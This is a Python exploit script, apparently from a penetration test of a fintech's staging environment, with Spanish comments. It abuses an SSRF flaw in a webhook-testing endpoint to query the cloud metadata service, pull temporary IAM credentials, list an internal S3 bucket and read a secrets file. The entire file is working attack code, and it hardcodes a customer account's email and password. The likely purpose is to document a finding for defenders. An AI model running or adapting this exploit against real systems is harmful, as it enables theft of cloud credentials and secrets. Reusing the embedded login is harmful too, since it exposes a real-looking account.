#!/usr/bin/env python3
"""
02_ssrf.py — Explotación de SSRF (FINV-001).  OWASP A10 / WSTG-INPV-19.
MITRE ATT&CK: T1552.005 (Cloud Instance Metadata API), T1530 (Data from Cloud Storage).

La función "probar webhook" de la API consulta cualquier URL del lado del servidor
sin lista blanca. Se abusa para alcanzar servicios internos no expuestos al
exterior: el servicio de metadatos (robo de credenciales IAM) y el bucket S3.
"""
import requests
from comun import BASE_URL, META_URL, S3_URL, guardar_evidencia, login, titulo


def fetch_via_ssrf(h, url):
    r = requests.post(f"{BASE_URL}/api/webhooks/probar", headers=h,
                      json={"url": url}, timeout=8)
    return r.json()


def main():
    titulo("FASE 1 · SSRF — pivote a servicios internos (FINV-001)")
    token = login("ana.torres@cliente.finvia.mx", "Primavera2024")
    if not token:
        print("  [!] No se pudo iniciar sesión.")
        return
    h = {"Authorization": f"Bearer {token}"}

    evid = {}

    print("  [1] SSRF -> servicio de metadatos (IMDS) para listar roles IAM")
    j = fetch_via_ssrf(h, f"{META_URL}/latest/meta-data/iam/security-credentials/")
    print(f"      rol expuesto: {j.get('cuerpo', j)}")
    evid["roles_iam"] = j

    print("\n  [2] SSRF -> robo de credenciales IAM temporales")
    j = fetch_via_ssrf(h, f"{META_URL}/latest/meta-data/iam/security-credentials/finvia-staging-role")
    print(f"      respuesta del endpoint interno:\n      {j.get('cuerpo', j)}")
    evid["credenciales_iam"] = j

    print("\n  [3] SSRF -> listar el bucket interno finvia-staging-assets")
    j = fetch_via_ssrf(h, f"{S3_URL}/finvia-staging-assets")
    print(f"      objetos del bucket: {j.get('cuerpo', j)}")
    evid["bucket_listado"] = j

    print("\n  [4] SSRF -> leer archivo de configuración con secretos")
    j = fetch_via_ssrf(h, f"{S3_URL}/finvia-staging-assets/config/app.env")
    print(f"      contenido:\n      {j.get('cuerpo', j)}")
    evid["config_env"] = j

    print("\n  [RESULTADO] Desde una cuenta de cliente se alcanzaron metadatos de "
          "nube y el bucket interno; se obtuvieron credenciales IAM y secretos.")
    guardar_evidencia("ssrf_FINV-001", evid)


if __name__ == "__main__":
    main()
